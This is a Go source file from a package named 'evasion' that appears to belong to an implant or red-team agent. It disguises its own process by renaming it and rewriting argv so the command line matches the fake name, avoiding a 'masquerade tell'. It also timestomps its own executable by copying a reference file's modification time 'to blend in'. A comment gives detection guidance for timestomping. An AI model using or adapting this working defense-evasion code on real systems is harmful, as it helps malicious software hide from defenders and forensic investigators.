package evasion

import (
	"fmt"
	"os"
)

// ApplyResult reports which disguise actions were applied and which were skipped
// as rest-gaps, so the operator gets honest feedback rather than a silent no-op.
type ApplyResult struct {
	Applied []string
	Skipped []string // "action: reason"
}

func (r *ApplyResult) apply(name string) { r.Applied = append(r.Applied, name) }
func (r *ApplyResult) skip(name, why string) {
	r.Skipped = append(r.Skipped, fmt.Sprintf("%s: %s", name, why))
}

// Apply runs the portable disguise steps described by the config. It is safe to
// call on any platform: unsupported steps are recorded in Skipped. It never
// aborts the process.
func (d DisguiseConfig) Apply() ApplyResult {
	var res ApplyResult

	if d.ProcessName != "" {
		if err := setProcessName(d.ProcessName); err != nil {
			res.skip("process_name", err.Error())
		} else {
			res.apply("process_name")
		}
	}

	if d.ScrubArgv {
		// Pass ProcessName so the argv scrub rewrites cmdline[0] to match the comm
		// set above, avoiding a comm-vs-cmdline mismatch (a masquerade tell).
		if err := scrubArgv(d.ProcessName); err != nil {
			res.skip("scrub_argv", err.Error())
		} else {
			res.apply("scrub_argv")
		}
	}

	if d.Timestomp {
		if d.TimestompRef == "" {
			res.skip("timestomp", "no reference file configured")
		} else if err := timestomp(selfPath(), d.TimestompRef); err != nil {
			res.skip("timestomp", err.Error())
		} else {
			res.apply("timestomp")
		}
	}

	return res
}

// timestomp clones atime/mtime from ref onto target. Detection guidance: compare
// a file's MFT $STANDARD_INFORMATION timestamps against $FILE_NAME, or flag files
// whose mtime predates their inode/creation time.
func timestomp(target, ref string) error {
	if target == "" {
		return fmt.Errorf("cannot resolve own executable path")
	}
	fi, err := os.Stat(ref)
	if err != nil {
		return fmt.Errorf("stat reference: %w", err)
	}
	mtime := fi.ModTime()
	// Use mtime for both atime and mtime; portable and sufficient to blend in.
	return os.Chtimes(target, mtime, mtime)
}

func selfPath() string {
	p, err := os.Executable()
	if err != nil {
		return ""
	}
	return p
}
